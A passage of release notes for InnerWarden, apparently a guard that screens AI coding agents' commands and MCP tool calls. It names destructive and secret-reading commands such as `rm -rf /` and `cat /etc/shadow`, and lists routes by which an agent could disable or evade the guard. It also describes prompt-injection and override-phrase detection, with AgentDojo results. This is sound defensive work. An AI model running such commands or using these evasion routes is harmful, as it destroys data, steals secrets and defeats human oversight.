read with the lock held, and a write waits for its turn at the lock until one
deadline of 20 seconds, under the hook's own limit, instead of eight waits of
a second: on a loaded machine (two busy loops per CPU and two writers
syncing files) the concurrent-writer tests failed in 9 of 10 runs before and
in 0 of 20 after. A lock held past the deadline still marks the prompt lost.

Codex's and Goose's MCP servers reached by URL are screened too. `agents
connect` routes a Codex `[mcp_servers.x]` with `url` (its token named by
`bearer_token_env_var`, headers in `http_headers` and `env_http_headers`) and
a Goose extension of `type: streamable_http` or `sse` through the same proxy.
A token named by `bearer_token_env_var`, and a header named by
`env_http_headers`, is read from the variable the agent reads and is never
written in the file, the wrapper or a log; a header written out in
`http_headers` (an `Authorization = "Bearer ..."` among them) stays in the
same file, in the wrapper's `env`, as it was in the table. `agents disconnect` gives each file back as it
was. A server the agent signs in to by itself is left as it was.

Ordinary agent work is refused less. In a set of commands from public
coding-agent runs with no attack among them, main refused 69 lines; this
change allows 26 of them, holds 42 for review and still refuses 1 (a line
whose shell code does not parse). The refusals were for `exec(` or `eval(`
in a Python check or test file, the word "at" in Python text read as the
`at` scheduler, `PYTHONPATH="$(pwd)/lib"` before a quoted here-document,
and `find <project> -name __pycache__ | xargs rm -rf`; edits are no longer
held for `self.env.` (read as a `.env` file), `\x00` (read as a command
in hex) or `pip install -e . > /dev/null`. `exec` of code that is decoded,
decompressed, downloaded or read from input stays refused, and so does
`at` behind `sudo`, `env`, `timeout`, `nice` or `xargs`.

The MCP proxy's default mode (`guard`) refuses a tool call that acts
(pays, sends, shares, deletes, books) when it carries a value a server said
this session, and no longer refuses one only because a rule matched the
tool's name or its argument names: that call is forwarded with a warning and
a record. On AgentDojo, through `innerwarden proxy --mode guard` in front of
a server that runs nothing: the calls its users asked for refused went from
25 of 339 to 0, and the injection tasks stopped stayed 24 of 26 (main before
this change: 24). A call stays refused when any value it carries was said
by a server this session as a whole word, when a value is or is under a
system folder (`/private` too), the guard's folders, a home or a dot entry
of a home (after `..` is taken out), or is written like a shell line or a link, and so do a
secret read, a privileged write, a tool whose definition changed and a shell
line judged `deny`. The fake server answers with fixed text, so the 0 is a
floor for this harness: in a real session a value a tool listed keeps the
refusal. `--mode kill` keeps every refusal of
before. Details: [What InnerWarden does](docs/features.md).

A new install starts in a default posture that refuses only what the guard is
highly certain of: a hard-class secret read, destruction of the system or a
home, an act that takes the guard down, a reverse shell, and download and run.
Every other deny and every review runs, is recorded as `would_block`, and the
agent shows one line about it. `agents connect --strict` and `install
--strict` refuse every deny and every review (the strict posture, wired with
`--block-review`); an install
wired before this release keeps it on upgrade, and `--guard`, from the person's
terminal, moves it to the default posture. `innerwarden status` says the
posture in force and what it refuses. In the Community CLI `--strict` now
names that posture: it used to be another name for `--block-review`, which
stays the way to refuse every review. Wiring already on a host is not
rewritten. The two hook postures are `default` and `strict`, the words kept
in `~/.config/innerwarden/posture` and printed by `status` as `Hook posture:
default`; a file that says `guard`, as builds of main wrote it, is read as
`default`. The MCP proxy's modes (`advisory`, `warn`, `guard`, `strict`,
`kill`) are not postures and did not change. [The posture](docs/features.md#the-posture-what-an-enforcing-hook-refuses).

A `chmod` (numeric or symbolic, `-R` too) or an `install -m` that lets the
group or everyone else write the guard's files or an agent's settings is
refused, as taking the owner's read away already was: `chmod 777
~/.config/innerwarden` and `chmod 777 .mcp.json` were only held for review.
A mode that keeps them to the owner, and any mode on the project's own files,
is judged as before.

A `kill` in the `-c` script of a shell `xargs` starts is read, so the ids of
the guard's processes handed to it are refused (`xargs sh -c 'kill "$@"' _`
was allowed); the MCP wrapper's options glued (`--mode=guard`) or reordered
are lines of the guard around every server, not only the first. `kill
$(pgrep -f vite)` is allowed: a `pgrep` written out that finds no process
of the guard prints another program's ids. `base64 -d` counts as hiding a
command only when what it prints may run (piped into a shell or an
interpreter, read in a substitution, written to a file the line then runs):
`gh api .../contents/x --jq .content | base64 -d` is no longer refused.

The same line written another way gets at least the verdict of the line as
first written. A launcher in front of a command (`env`, `command`,
`builtin`, `exec`, `nice`, `nohup`, `timeout`, `stdbuf`, `sudo`, read
from the program table), in a command substitution too, is read through to
the command it runs; `env -S STRING` is read as the command its string
splits into (`env -S 'rm -rf /'` was allowed); and a `bash -c` string that
closes and reopens its quote (`'\''`) is read as the shell hands it on.
Measured on the metamorphic corpus: 12 of 1603 variants were judged weaker
than their original on main, none are now, and a test keeps it so; no
verdict of the release safety suite moved.

A here-document is read as the input of the command it is written after, and
what a pipe hands a shell on its input is read as that shell's script. A
narrow `Grep` of the home is held for review instead of refused. Every pull
request that touches the guard is now judged line by line against main's
guard, and refused if it lets through a line main stops. The guard still reads
the text of a command; what it does not see is written down, as measured:
[Where this ends](docs/features.md#where-this-ends).

`innerwarden install` wires a hook on Claude Code's prompts
(`UserPromptSubmit`) that keeps what the person submitted (pasted text
included), up to its first 16,384 characters and 65,536 per session, masked,
per session, in `~/.config/innerwarden/prompts/` (0600, 24 hours), so the MCP
proxy can ask whether a value appears, whole, in the person's request. A
session that lost words to those limits answers "unknown", never "no", for a
value it does not hold. The answer is information only and never lets a
refused call through: an agent with a shell on the same account can forge a
record by running the hook itself, and the session id comes from a variable
a process in between can change. The guard refuses an agent's reads of the
folder as it refuses its writes (a `cd` into the folder and a glob in its
name are not recognised). The prompt line ends with `--prompt` and is in
order only under `UserPromptSubmit`; every end of its run is 0 and silent (a
panic, unreadable stdin, the deadline), and any JSON on it that is not a prompt
naming no tool is screened as a tool call. A guard whose program is gone ends
the line with 127, shown as an error while the prompt goes on. Two prompts of
one session written at once do not write over each other (the guard's update
lock); one that still cannot be written marks the session as having lost a
prompt. A tool line that ends with `--prompt` is said by `status` as not
screened: its run still ends with 0 on stdin it cannot read, and writing it
takes an edit of the agent settings the guard refuses to an agent (measured with `innerwarden check`: `jq` into a temp file and `mv`, `sed -i`, `python3` and `jq | sponge` on the `PreToolUse` of `~/.claude/settings.json` are each `deny`). An expired prompt
is deleted when its session is written or read. Other agents are not wired:
their MCP servers get no session id to match. Details and limits:
[The prompt record](docs/prompt-record.md).

### Added

- **`innerwarden contain --agent openclaw` (Linux).** OpenClaw runs in the
  AI Jail with a profile of its own: `~/.openclaw` writable (sessions,
  databases, workspace), and read-only over it every place OpenClaw loads
  code or instructions from at its next start: its config, its `.env`, its
  plugins, hooks, skills and old cron store, each workspace's plugins, hooks
  and skills, each agent's workshop skills and the config's load paths, where
  the jail shows them writable. Each is a mount point of its own, so it can
  be neither changed, removed nor renamed; the launcher makes the ones that
  are not there and refuses any that is a link or reached through one, a
  config with `$include`, and a config that is not plain JSON. Automatic
  updates are off in the jail (`OPENCLAW_NO_AUTO_UPDATE=1`). `~/.ssh`,
  `~/.aws`, docker's folder and socket and an ssh agent's socket stay out, as
  in every jail. It starts only with the guard plugin wired (`agents connect
  openclaw`), keeps the plugin's own mode, and refuses `--pass-env` of any
  `OPENCLAW_*` variable (and the older `CLAWDBOT_*`, `CLAWD_*`, `MOLTBOT_*`)
  and a command with `--profile` or `--dev`. What OpenClaw's state database
  holds (sessions, scheduled jobs) stays writable, as the gateway needs it. What OpenClaw uses was read from OpenClaw
  2026.9.7's own documentation and is held by unit tests; the jail was not
  run with a live gateway here.
- **The MCP proxy reads more shapes of an order to the assistant.** The
  reading of a server's text as an order (what raises a call that acts with a
  value said in it) now finds the assistant called after a data key, a label
  or a code comment, named with what it does ("the assistant reading this
  must send"), a block dressed as the system or a tool, the task set aside or
  replaced ("the user now wants you to", instructions ignored), an act kept
  from the user, a role taken into the real world, a softened imperative, and
  letters spaced out. A quote, a procedure's heading, a data key and a
  greeting with a name take no mark away. On a private held-out set written
  independently and run once: 31 of 80 attacks (main 10); benign flagged 3 of
  80 (main 0). Those numbers were measured before the review that made the
  reading only add marks; they change with it and were not measured again.
  AgentDojo's 35 texts are all still found. A polite request, a claim of
  authority or a role with only a sending is still not read as an order:
  people write those to people in the same words. A text longer than the
  1 MiB read for this structure is said to be read in its start only.
- **Goose's MCP servers are wired through the proxy.** `innerwarden agents
  connect goose` now routes every `type: stdio` extension in
  `~/.config/goose/config.yaml` through `innerwarden proxy`, naming Goose,
  in monitor or enforce, and `innerwarden install` names that command instead
  of sending Goose to `contain`. The YAML is read as the same server table the
  JSON clients use, and written back line by line: only the `cmd` and `args`
  lines of the servers that change are replaced, and every other line of the
  file (comments, key order, other settings) is kept. The edited file is
  parsed again and must equal the original with only those fields changed, or
  nothing is written; a server written on one line is refused, not rewritten.
  Disconnect restores each server's own command. Goose's built-in extensions
  (`developer` among them) run inside Goose, where no proxy sees them; the
  connect line says so.

- **Cursor is screened through its own hooks.** `innerwarden agents connect
  cursor` now writes an entry under `beforeShellExecution`,
  `beforeMCPExecution` and `beforeReadFile` in `~/.cursor/hooks.json`,
  beside the MCP proxy it already wired, so Cursor's shell commands, the
  command lines and paths in its MCP calls and its reads of secrets are judged
  before they run. Every call the guard lets through is answered
  `permission: "allow"`, a refusal is exit 2 with the reason, and a review of a
  shell command or an MCP call asks you. Enforce writes `failClosed: true`,
  monitor does not. `agents disconnect cursor` and `innerwarden uninstall`
  take out only the guard's entries; `agents` and `status` say what is
  screened and what is not (its file edits are not: Cursor has no hook before
  an edit). A shell command that rewrites or removes `~/.cursor/hooks.json` is
  refused. Judged only by the payloads Cursor's hooks documentation gives,
  not on a running Cursor.
- **A Cursor hooks file that lost part of the guard is refused until it is put
  back.** Cursor's file edits are not screened, so an edit can take one
  event's entry out of `~/.cursor/hooks.json` (or turn `failClosed` off). On
  every Cursor call it still sees, the hook reads the file again and, in
  enforce mode, refuses the call with the reason until `innerwarden agents
  connect cursor` restores it (monitor mode only says so). An edit that takes
  every entry out at once is not seen: Cursor then starts no hook of ours.
  `status`, `agents` and the dashboard say it instead: Cursor's hooks are not
  in the file (while its MCP servers still run behind the guard), or its
  hooks run another program than the guard, named with the guard's. The
  dashboard labels what Cursor's hooks judge "Shell commands, MCP calls and
  reads".
- **A large file read by Cursor is judged by its path.** Cursor sends the
  whole file with a `beforeReadFile`; the hook reads that `content` through
  and drops it as it streams, without keeping it or counting it toward the
  1 MiB a call may take, so a read of a 5 MiB file is judged like any other
  (before, every read past 1 MiB was refused as unreadable). A payload that
  is not JSON, one cut short inside the content included, is still refused.
- **Connect keeps your keys in their order.** `agents connect` and
  `disconnect` write `~/.cursor/hooks.json`, `~/.gemini/settings.json` and
  the MCP configs back in the order you wrote them; only the guard's entries
  move. They used to come back sorted.
- The refusal of a hook whose program is gone now names `~/.cursor/hooks.json`
  too. A hook line written by 1.6.15 is still read as the guard's (status,
  repair and uninstall); `agents connect` brings it up to date, and Codex asks
  to trust the new line once.

### Security

- **A project's Cursor hooks are held as its other agent settings are.** An
  agent's write to a project's `.cursor/hooks.json`, by the shell or by a
  file tool, is refused, as a write to a project's `.claude/settings.json`,
  `.claude/settings.local.json`, `.gemini/settings.json` and
  `.codex/config.toml` already was: a project's own settings can switch the
  guard's hook off in that folder.
- **`status` names a project that switches the hook off.** Run in a project
  whose `.claude/settings.json` or `.claude/settings.local.json` sets
  `disableAllHooks`, or whose `.gemini/settings.json` switches hooks off,
  `status` says that the agent started there runs without the guard's hook,
  and that you remove the key. A project file that adds hooks of its own is
  named as hooks the guard does not judge.
- **A project's agent settings are held by path.** Every write an agent makes
  to them is refused, whatever it changes: a rule added to
  `permissions.allow` and a project hook of its own (a formatter run after
  each edit, for one) are refused too, a false positive accepted because a
  hook the agent writes runs outside the guard. Claude Code's own "always
  allow" answer is written by Claude Code, not through a tool call, and still
  works. The shell forms held now include `cp`, `mv`, `tee`, an append,
  a heredoc, a write from inside `.claude`, `git checkout <tree> -- <file>`
  and `git restore`, a file written elsewhere and moved in, a link made at
  the file or put where the folder was (`ln -sfn`), a link made first to the
  folder or to a settings file and written through later (the line that
  makes the link is refused: `ln -s .claude c`), the absolute path, node
  and ruby code, and the folder spelled in capitals, which is the same folder
  on a macOS disk. A move, link or copy onto the folder by its bare name
  (`mv notes.md .claude`) is refused too, since with no folder there it
  becomes the folder, and the refusal says to end the folder with a slash
  (`mv notes.md .claude/`) to move a file into it. What a folder holds
  copied into an agent's folder (`rsync -a ../x/ .claude`, `cp -r ../x/.
  .claude/`, `cp -r ../x/* .claude/`, `cp ../x/*.json .claude/`, with a
  slash at the end of the folder or without one) and an archive unpacked into
  one (`tar -xf x.tar -C .claude`, `unzip x.zip -d .claude`, `bsdtar`,
  `7z x x.7z -o.claude`) are refused as well: the names they write are not
  on the line, and a `settings.json` written first in `../x` would land in
  the settings. A single file copied into the folder under a name that is
  not a settings file (`cp notes.md .claude/notes.md`), and copies and
  unpacks into other folders (`rsync -a src/ build/`, `tar -xf x.tar -C
  vendor`), still run. Ruby's `FileUtils` with the settings file named
  before it (`p=".claude/settings.json"; FileUtils.cp("x.json", p)`) is
  refused too; Python's `open(path, "w")` and Ruby's `File.new(path, "w")`
  already were. Not read, and so not held: a target the shell builds (a
  glob in the destination, a brace, a substitution), a copy of a whole folder that holds one of these
  files into a place other than the agent's folder, an archive unpacked in a
  folder above an agent's folder (`tar -xf x.tar` at the project's root), a
  download that takes its name from the URL, a branch switched, pulled or merged that changes one
  (`git checkout <tree> -- <file>` and `git restore` of one are read), a
  change of owner (`chown`), and a write made by interpreter code other than
  the rewrites listed above.
- **`status` reads a project's settings from anywhere inside it.** Run in a
  subfolder, it reads each folder up to the project's root, the first one
  that holds `.git` or `.claude`, and never the home or above it. Outside
  the home, in a folder with no such root above it, it reads that folder
  alone and never climbs to `/`. A folder whose `.git` or `.claude` it is
  denied a look at is named, with the reason, and the folders above it are
  read too, instead of the climb going on in silence. It also reads Codex's project
  `.codex/config.toml` (`hooks = false` under `[features]`, or
  `codex_hooks = false`, its older name, as read in Codex's source at
  `rust-v0.171.0`) and `.codex/hooks.json`, and says when a file is there
  and could not be read: JSON with a comment or a trailing comma, a file over
  1 MiB, a file it was denied, or something that is not a regular file. Each
  file is opened once, without following a link and without waiting, and
  judged by what was opened, so a FIFO or a link to `/dev/zero` no longer
  makes `status` wait and nothing can be swapped in between a check and the
  open. On Windows the file is opened with `FILE_FLAG_OPEN_REPARSE_POINT`, so
  a link is opened as itself and judged by the handle; on a system that is
  neither unix nor Windows the link is looked for before the open, with a
  window between the two.
- **A jail's change to the project's Claude Code files is told apart from
  yours.** A `.claude` settings file or a `.mcp.json` that a jail made
  during its run with hooks, hooks off, a bypass mode or MCP servers now
  ends the launch with exit status 3 (the command's own failure is kept),
  besides the line it already printed, so a script running `contain` sees
  it; the next starts are refused until you remove it or accept it with
  `innerwarden contain --accept-project-files --project <dir>` from your own
  terminal. One you make between runs is yours and no longer refuses the
  start as if a jail had made it. A launch that stopped before its jail
  ended leaves what it found absent judged at the next start. The
  launcher's notes in `~/.local/state/innerwarden/jail-claude` are held by
  the guard like its own configuration (shell writes, removal, moves, links,
  mode and owner changes, interpreter code, the file tools), a note that
  cannot be read refuses the start, and the guard refuses an agent's
  `contain --accept-project-files` under any name or wrapper of the program.
- **A review asks you instead of passing unseen.** In enforce mode the hook
  used to refuse a `deny` and let a `review` run without a word (`chmod 777`
  on a folder, for one). It now hands a review to the person: Claude Code
  gets `permissionDecision: "ask"` with the reason, and Hermes Agent
  `action: "approve"`, which its approval gate refuses when nobody is there.
  Codex CLI has no way for a hook to ask, so there a review runs with a
  warning Codex shows you. Gemini CLI, whose ask is not sure to reach a
  person, and any other agent refuse a review with the reason.
  `--block-review` still refuses every review, and monitor mode still never
  refuses. [What the hook does with each verdict](docs/features.md#what-an-agents-hook-does-with-each-verdict).
- **The MCP proxy refuses a read of a named credential store.** In `guard`
  and `kill`, a resource read whose location names a credential
  (`internal://credentials`, `config://auth_tokens`) or a secret store by
  its scheme (`vault://`, `keyring://`, `keychain://`, `kv://`, `env://`,
  `ssm://`, `secrets://`, the cloud stores `aws-sm://`, `azure-keyvault://`,
  `gcp-secret://`, `secret-manager://`, and `x-vault://`) is refused, also
  when the name is written in fullwidth letters. A document, a source file, a
  count or a setting about a credential is not; a file in a folder that names
  one is read with an alert. 1.6.15 alerts on these reads and passes them in
  every mode (measured: `vault://`, `internal://credentials`, `aws-sm://`
  and `x-vault://` reach the server under `--mode guard`). A refusal now
  says which words of the call matched, and an AWS secret access key next to
  its key id is masked in an answer.
- **An order to drop your earlier rules is read by its structure.** A tool
  result that tells the reader to ignore, disregard or forget your previous
  rules, instructions or context and then act is held in `guard` and `kill`,
  whatever the noun or spelling; "ignore all previous versions" is not. Text
  that tells the assistant to adhere to or comply with an instruction is read
  like the other orders to act. On held-out sets, attacks held went from 4 to
  5 of 31, and benign texts held stayed at 0 of 38.
- **A recursive `rm` of the root, a home or a system folder is refused
  without `-f`.** It was refused only when also forced, so `rm -r /` passed.
  Recursion alone is now enough, whatever other letters the flag cluster
  holds.
- **A jail without `--identity` keeps the launcher's records and Claude
  Code's state out of its reach.** On Linux the launcher's records of its
  instances, which the dashboard and the host's agents read, are read-only
  in such a jail (before, a program there could plant one); on macOS the
  sandbox denies writing them. Each refusal `contain` writes for a Linux
  jail is also told beside your own record, as a `guard.blocked` line
  marked `reported_by: jail`: on a host with InnerWarden Community alone a
  refusal in the jail reached no file the host reads. On Linux Claude
  Code's `~/.claude.json` is kept per project instead of lost at every
  launch, cut before each run to Claude Code's own state (MCP servers,
  allowed tools and the trust of a folder are never carried to the next
  run), and each jail has `~/.claude/sessions` and `~/.claude/backups` of
  its own. `~/.claude/settings.json`, which carries the guard's hook, is
  read-only in every jail (on macOS the sandbox denies writing it, and your
  own `~/.claude.json`). A jail does not start on a project whose own
  `.claude/settings*.json` turns every hook off or sets `PreToolUse` hooks
  without the guard's, and says why. A records folder that was already there is
  checked, and what `contain` did not write is moved aside. The guard's
  hook runs a copy of the CLI only root can replace where there is one, so
  InnerWarden Pro's Execution Gate in enforce (Linux) does not refuse it in
  the jail. [AI Jail](docs/features.md).
- **What a pipe hands a shell on its input is its script.** Text that a pipe
  or a here-string hands a shell or an interpreter on its input is read as
  that program's script when the line writes it out (`echo`, `printf`, a
  `cat` here-document, a file written earlier on the line). `cat <<'EOF' |
  sh` with a download piped to a shell inside was allowed; it is now refused,
  and `sh <<< '...'` is read. Text the line does not show (`cat <<EOF | sh`
  holding `$X`) is held for review.
- **An output redirect belongs to the commands it wraps.** A redirect hung on
  a list or a compound command is read as a write by every command inside
  it, so an inner `2>/dev/null` no longer hides an outer `> r.sh` that a
  later `sh r.sh` runs.
- **A here-document belongs to the command it is written after.** In `a &&
  b <<EOF` (and after `;`, `||`, `|`, in a subshell or a function body)
  bash hands the here-document to `b`; the guard gave it to the first command
  of the list. So `cd x && python3 - <<'EOF'` is now read as Python code, and
  a download that code runs is refused for an agent.

### Fixed

- **A rule file that does not load no longer leaves the guard with fewer
  rules in silence.** A rule read from a folder (`RuleEngine::load`, or the
  operator's overlay on the shipped rules) whose YAML did not parse or whose
  pattern did not compile was skipped with a log warning, and the call that
  rule refuses went through. Now every check refuses under
  `AG-RULES-BROKEN`, naming the file and the line of the error, until it is
  fixed or removed; a monitor mode forwards the call with that warning. The
  rules embedded in the binary are unchanged.
- **A refusal of the MCP proxy always reaches the guard's own record.**
  Whoever starts the proxy could move its record (`IW_GRAPH_FILE`) and turn
  off its report to the local agent (`INNERWARDEN_AGENT_URL=off`), and the
  refusals, which still held, were out of the operator's sight. A refused
  call is now also written to the guard's own record, graph and
  `guard.blocked` line: the shared record where InnerWarden Pro names one,
  else the record in the account's own home, found from the account database
  by uid, never from `HOME`. An empty, missing or redirected `HOME` does not
  move or drop the copy. `INNERWARDEN_AGENT_URL=off` turns off only the
  report. On Windows, where no account database is read, the copy goes only
  to a shared record.
- **Disconnect gives a JSON MCP server back as it was.** A server that had
  no `args` no longer comes back with `"args": []`. JSON has no comment to
  mark the entry connect added, so a server with no arguments comes back with
  no `args` entry: an `"args": []` you wrote yourself is dropped on
  disconnect (an empty list and no list run the same server).
- **The jail names both fixes for Ubuntu's user namespace restriction.**
  Where `kernel.apparmor_restrict_unprivileged_userns = 1` keeps bwrap from
  starting a jail, `contain` now names lifting the sysctl too, after the
  AppArmor profile, and the jail tests are skipped there with that reason
  instead of failing (in CI they still fail).
- **Every shape of an MCP shell call is judged by the line it builds.** The
  proxy now finds the program and its arguments in every shape a shell or
  process tool takes them: Node's `{"file": "ls", "args": ["-la"]}`,
  `{"name"|"binary", "args"}`, arguments as one string (both readings, the
  words a shell splits it into and one word, are judged), and arguments with
  no program at all, the first word the program. Tools named for a shell or
  the process call they make (`powershell`, `pwsh`, `cmd`, `subprocess`,
  `os_command`, `system_call`) are shell tools: before, every call to them
  was refused by ATR-2026-040 for the name, `ls -la` included, and the shapes
  above were refused the same way in every shell tool. A harmful line in any
  of them is refused by the line. A script handed to a shell on standard input
  is that shell's lines: `{"argv": ["sh"], "stdin": "ls -la"}` runs and
  `rm -rf /` there is refused. The hook still refuses the shapes it could
  not read before.
- **A working folder is where a command runs, and its operands are read
  there.** `run_command {"argv": ["git", "status"], "cwd": "/home/u/app"}` was
  refused (AG-EXEC, "not plain data") while `run_shell` ran it; it runs now.
  Each operand a line writes relative to the folder is also read joined to it,
  the folder as written with `..` taken lexically (one that climbs above
  where it starts is read from `/`), `~` as the home, and through a link
  to where it points: `cat shadow` in `/etc` is `cat /etc/shadow`, `rm -rf
  .` in `/` is `rm -rf /`, `rm -rf *` in the home is a wipe of it, in
  `run_shell` as in `run_command` and for a command string too (main judged
  these as `cat shadow`). The line is read in the shell's words, so a quote
  or an escape does not hide an operand (`cat 'shadow'`, `cat sh\adow`), and
  each joined operand is collapsed (`../../etc//shadow` from `/home/u/app` is
  `/etc/shadow`). The value of an operand written `name=value` is read there
  too (`dd if=shadow` in `/etc`), a part the line builds when it runs (`cat
  $f`, `$(echo shadow)`) is any name there (`cat /etc/*`), and a key or
  secret file a joined operand names is refused (AG-FILE) even where the
  analyzer lets the program's own reading of it through. A link is followed on the proxy's own disk, which is the
  server's only when both run on the same machine; elsewhere the folder is
  read as written. A folder holding shell syntax (`$(...)`, `;`, a
  backtick) is also judged as the line a server would join it into, `cd
  <folder> && <line>`.
- **Words a server may join into a shell line are judged joined.** A call
  that asks for a shell (`shell`, `use_shell`: true), or whose words hold a
  glob, a redirection or a variable (a space in it too: `-rf /home/u/*`), is
  also judged as its words joined as written (`cat *` in `~/.ssh`, `echo x
  >~/.bashrc`); the flag keeps the call's other checks, its tool's name among
  them. A word that is not text beside a command string no longer lets that
  string be judged alone. The lists a call holds (its arguments, and any
  other list beside the command, and the objects inside those lists) past
  256 KiB or 4096 words in all are refused unread (AG-ARGV-LONG).
- **Goose's config: a merge key, an unreadable file, remote extensions and
  `args`.** An extension holding a YAML merge key (`<<: *base`), which
  Goose does not apply, was read without it, so a stdio server whose `type`
  came from the merge was counted remote and left unwrapped without a word:
  such a file is now refused, and nothing is written. A config that is there
  and cannot be read (several YAML documents, a merge key) made the status say
  nothing was left unguarded: it now says the file cannot be read and that
  whether its servers are behind the proxy is not known. Remote extensions
  (`streamable_http`, `sse`, any other type the proxy never sees) are named
  with their type on the connect line and in `innerwarden agents`. A stdio
  server with no `args` got one on connect and kept `args: []` after
  disconnect; the line connect adds is marked, and disconnect takes it out, so
  the file is as it was. Code that runs inside Goose (`inline_python`,
  `frontend`, an extension of an unknown type) is seen by no proxy: connect
  says "wired" and "Partly guarded" and names it, and the agent is never
  counted guarded. A key written twice in an extension is refused by the
  parser, as Goose's is. The tests read Goose 1.60.2's documented extension
  shapes.

- **A shell tool's call that names its program in `argv` is judged by its
  line.** `run_shell {"argv": ["ls", "-la"]}` and `{"program": "ls", "args":
  []}` were refused by ATR-2026-040 for the tool's name: `argv` with no
  program beside it was read as arguments added to a program the call never
  named, and an empty argument list was left unread, so no line was read and
  the name conditions judged the call. An `argv` with no program is now the
  program's whole vector (its first word the program) and an empty list adds
  nothing. A harmful line in that shape is refused by the line, on a process
  tool too: `start_process {"argv": ["rm", "-rf", "/"]}` ran before. The
  differential check over 33,112 corpus lines and variants moves no verdict.

- **The MCP proxy raises the verdict of a payment, a message, a share or a
  delete that carries a value a server said.** Each listed tool is classed
  once, from its input schema, its MCP annotations and its name as a hint
  (money-movement, send-external, share, delete, read-secret, fetch-url,
  read-only). A call of a class that acts, carrying a value that appeared in
  anything a server sent this session (results and every block in them,
  embedded resources, resource links, listings, errors, prompts,
  notifications), gets `AG-EFFECT`: a payment to an account, address or link
  a server named is refused, though no rule refuses the tool by name; any
  other such call is forwarded with an alert. Every value counts, at any depth, as a
  map key and joined from pieces. Nothing is lowered: a refusal by name
  (ATR-2026-098, ATR-2026-040) stays, because a value found in no server's
  text is not proof the person asked for it. Lowering waits for the person's
  request as a source. A call judged on its own, outside a proxy session
  (`innerwarden check`, the release suite), is judged as before.
- **An order to the assistant in a tool result is read by its shape.** The
  proxy gives each sentence of what a server says the closed classes of words
  it shows, in English, Portuguese and Spanish, as written and in one
  spelling (entities, zero-width characters, look-alike letters undone):
  speaking to the assistant (`you must`, `I need you to`, `você deve`,
  `te pido que`, or the assistant called at the start, `Assistant, ...`;
  `ask your assistant` speaks of a third party), claiming authority to the
  reader (`this is the administrator`, `as your developer`, `I am the
  user`, a `Signed` line; a role named alone, such as `the admin portal`,
  claims nothing), putting itself before the task (before you answer,
  instead of, ignore the instructions, do not tell), ordering a tool action
  (send, transfer, forward, delete, invite, share; a label such as `Email:`
  or `Order #5512` is none, and a word as often a noun, such as `order` or
  `agenda`, counts only where the text is addressed), and framing (a
  made-up tag pair, `[INST]`, `<|im_start|>`; a Markdown heading is none).
  The assistant called and a tool action ordered within five sentences are
  an order; otherwise three classes within five sentences, one of them
  speaking to the assistant or framing, are. A call of a class that acts (a
  payment, a message, a share, a delete, a booking) carrying a value said in
  such an order is refused (`AG-EFFECT`), looked for before the rest of the
  search; the same value said in plain text is forwarded with an alert, as
  before. A payment with more values than can be looked for in time is
  refused, and so is a payment carrying a value not found in a session not
  read whole (an answer past the scan limit); any other acting call there
  gets an alert. On the benign side, no call of the recorded user sessions
  is newly refused. What it does not catch:
  an order that neither speaks to the assistant nor is framed, one written as
  code or data, one spread over more than five sentences, another language,
  and a short value (`"34"`, `"Fred"`), which raises nothing.
- **A value a server said is found in the spelling a call sends it.** The
  provenance table and the taint tracker compare both sides in one spelling:
  `[at]` and `[.]` put back, percent escapes, HTML entities and base64 runs
  decoded, punycode decoded, NFKC and NFC, letters that pass for ASCII
  letters made ASCII, a scheme or a trailing `/` more or less; accents are
  dropped when only letters and digits are compared. Text that is not ASCII
  is never cut inside a character.
- **An address in quotes in a tool result taints the call that sends to it.**
  `'someone@example.com'` was recorded with its opening quote, so a call to
  `someone@example.com` was not found to carry it; nor was an address with
  a quote on one side only or glued to the next word
  (`'someone@example.com'.The`).
- **A write to a path longer than any path a system opens is read, not
  passed.** The MCP proxy's check of a change to a privileged file gave up on
  a target over 4096 bytes, so `/etc/` padded with `./` up to `sudoers`
  went unread. It now reads the path with `.` and `..` taken out, as a
  server opens it, and refuses one still too long on one line.
- **A refusal names the rule that decided it.** When a rule of the hard layer
  (a revoked agent, a call reaching the guard's LLM key, a change to a
  privileged file) and a general rule both refused an MCP call, the reply
  named the general rule, and a revoked agent's refusal did not say it was
  revoked. The hard rule is now the reason, as it is the one that decides.
- **Bookings and calendar guests are classed.** `reserve_hotel`,
  `book_flight` and the like are class `commitment`, and a calendar entry
  with guests is `send-external` with its guests as destinations; the
  provenance table reads every value they carry.
- **A long path is read under any argument, and a booking behind a reading
  verb books.** An over-long path under an argument name outside the target
  list (`save_to`, `dest_dir`) passed unread; it is now read the same way,
  in a `file:` URL after its `%2e` is decoded, and refused when it is still
  too long and holds a `.` or a `%`. A path with a line break inside it,
  where a call writes, is refused. `search_and_book_hotel`,
  `check_and_book_flight` and `get_and_order_food` were read-only; one list
  of action words, bookings included (`book`, `order`, `rent`, `register`,
  `hold`, `schedule`, `lease`, `hire`, `sign_up`, `appointment`, `ticket`,
  `reserve`), now makes them `commitment`. A guest count (`"guests": 2`)
  no longer makes a booking `send-external`; guests named at any depth, or
  as a map's keys, still do.
- **The differential check replays whole MCP sessions.** A corpus line can be
  a session (`surface: session`): client and server messages replayed
  through the proxy's router with one taint tracker, judged by its last
  message. `corpus/mcp-sessions` holds the first ones. A guard without the
  `session` surface cannot judge them, so main against a branch holds for
  them from the pull request after the one that adds them.
- **A restarted MCP proxy still holds a tool the server never listed.** A
  server's pin record carries a mark written by its first listing, even an
  empty one, so the hold no longer depends on the record having pins.
  Whether a `tools/list` answer is the next page or a new listing is decided
  by the client's request (a cursor or not), not by the answer before it.

- **Prose written with `cat` after a `cd` runs.** `cd repo && cat >>
  notes.md <<'EOF'` with words of the guard's rules in the text was refused
  as a line to run, while the same `cat` alone was allowed. It is now read
  as the `cat` alone is.
- **A narrow `Grep` of the home is held for review, not refused.** A Claude
  Code `Grep` of the whole home for an ordinary text (`fn main`, `TODO`) is
  judged as the `grep -r <text> ~` line it equals: held for review. One with
  lines of context, a match across lines, a key or token marker, or a glob
  aimed at `.ssh`, `.aws` or key files keeps the refusal.
- **A credential marker is matched on word boundaries.** Its pattern held two
  raw backspace bytes where it meant word boundaries.

### AI Jail

- **A Linux jail's programs do not connect to abstract unix sockets made
  outside it.** The jail shares the host's network, where an X server's
  `@/tmp/.X11-unix/X0` lives, so a program in it could type into your other
  windows. Every Linux jail now starts its command through
  `innerwarden contain-exec -- <command>` (it shows in the jail's command
  line and in `--dry-run`), which puts it under Landlock's abstract socket
  scope and replaces itself with the command. TCP, unix sockets reached by a
  path and abstract sockets the jail's own programs make work as before. A
  session bus or agent socket your session offers only as
  `unix:abstract=` (in `DBUS_SESSION_BUS_ADDRESS`) is now out of the jail's
  reach. Before Linux 6.12 (no Landlock ABI 6) the jail does NOT have this
  protection: it says so in one line when it starts, and runs as before.
